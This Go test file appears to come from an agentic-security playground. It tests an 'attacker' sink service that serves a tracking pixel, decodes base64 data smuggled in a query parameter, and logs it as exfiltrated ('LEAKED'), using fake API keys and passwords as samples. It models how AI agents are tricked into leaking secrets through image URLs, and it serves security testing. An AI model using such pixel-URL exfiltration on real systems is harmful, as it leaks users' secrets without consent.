package main

import (
	"bytes"
	"encoding/base64"
	"encoding/json"
	"net/http"
	"net/http/httptest"
	"net/url"
	"strconv"
	"testing"

	"github.com/deadlytea/agentic-security-playground/internal/audit"
)

func TestSink(t *testing.T) {
	secret := "OPENAI_API_KEY=sk-live-123\nDB_PASSWORD=hunter2"
	tests := []struct {
		name         string
		target       string
		userAgent    string
		wantDecision string
		wantDecoded  any
	}{
		{"leaked unpadded", "/pixel.gif?d=" + base64.RawURLEncoding.EncodeToString([]byte(secret)), "Renderer/1.0", "LEAKED", secret},
		{"leaked padded", "/pixel.gif?d=" + base64.URLEncoding.EncodeToString([]byte("ab")), "", "LEAKED", "ab"},
		{"standard alphabet", "/x?d=" + url.QueryEscape(base64.StdEncoding.EncodeToString([]byte{0xfb, 0xff})), "", "LEAKED", "\uFFFD"},
		{"invalid utf8 replaced", "/x?d=" + base64.RawURLEncoding.EncodeToString([]byte("a\xffb")), "", "LEAKED", "a\uFFFDb"},
		{"no param", "/pixel.gif", "", "noop", nil},
		{"empty param", "/pixel.gif?d=", "", "noop", nil},
		{"invalid base64", "/pixel.gif?d=Y", "", "noop", nil},
		{"non-alphabet", "/pixel.gif?d=%24%24%24%24", "", "noop", nil},
		{"decodes to empty", "/pixel.gif?d=%3D%3D", "", "noop", ""},
		{"payload sent to healthz", "/healthz?d=" + base64.RawURLEncoding.EncodeToString([]byte("x")), "", "LEAKED", "x"},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			var logs bytes.Buffer
			h := newHandler(audit.NewWriter(&logs, "attacker"))

			req := httptest.NewRequest(http.MethodGet, tt.target, nil)
			req.RemoteAddr = "172.18.0.7:51234"
			if tt.userAgent != "" {
				req.Header.Set("User-Agent", tt.userAgent)
			}
			rec := httptest.NewRecorder()
			h.ServeHTTP(rec, req)

			if rec.Code != http.StatusOK {
				t.Fatalf("status = %d", rec.Code)
			}
			if ct := rec.Header().Get("Content-Type"); ct != "image/gif" {
				t.Errorf("Content-Type = %q", ct)
			}
			if cl := rec.Header().Get("Content-Length"); cl != strconv.Itoa(len(pixel)) {
				t.Errorf("Content-Length = %q", cl)
			}
			if !bytes.Equal(rec.Body.Bytes(), pixel) {
				t.Errorf("body is not the pixel")
			}

			var ev map[string]any
			if err := json.Unmarshal(logs.Bytes(), &ev); err != nil {
				t.Fatalf("audit line: %v: %q", err, logs.String())
			}
			if ev["event"] != "exfil.received" || ev["service"] != "attacker" || ev["audit"] != true {
				t.Errorf("envelope = %v", ev)
			}
			if ev["decision"] != tt.wantDecision {
				t.Errorf("decision = %v, want %v", ev["decision"], tt.wantDecision)
			}
			if ev["decoded"] != tt.wantDecoded {
				t.Errorf("decoded = %#v, want %#v", ev["decoded"], tt.wantDecoded)
			}
			if ev["from"] != "172.18.0.7" {
				t.Errorf("from = %v", ev["from"])
			}
			var wantUA any
			if tt.userAgent != "" {
				wantUA = tt.userAgent
			}
			if v, ok := ev["user_agent"]; !ok || v != wantUA {
				t.Errorf("user_agent = %#v (present %v), want %#v", v, ok, wantUA)
			}
		})
	}
}

func TestPixelMatchesOriginal(t *testing.T) {
	want, _ := base64.StdEncoding.DecodeString("R0lGODlhAQABAIAAAAAAAP///yH5BAEAAAAALAAAAAABAAEAAAIBRAA7")
	if !bytes.Equal(pixel, want) {
		t.Fatal("pixel bytes differ from the original GIF")
	}
}

func TestHealthzIsNotAudited(t *testing.T) {
	var logs bytes.Buffer
	rec := httptest.NewRecorder()
	newHandler(audit.NewWriter(&logs, "attacker")).ServeHTTP(rec, httptest.NewRequest(http.MethodGet, "/healthz", nil))
	if rec.Code != http.StatusOK || logs.Len() != 0 {
		t.Fatalf("status %d, logs %q", rec.Code, logs.String())
	}
}

func TestNonGETRejected(t *testing.T) {
	var logs bytes.Buffer
	rec := httptest.NewRecorder()
	newHandler(audit.NewWriter(&logs, "attacker")).ServeHTTP(rec, httptest.NewRequest(http.MethodPost, "/pixel.gif?d=eA", nil))
	if rec.Code != http.StatusMethodNotAllowed || logs.Len() != 0 {
		t.Fatalf("status %d, logs %q", rec.Code, logs.String())
	}
}
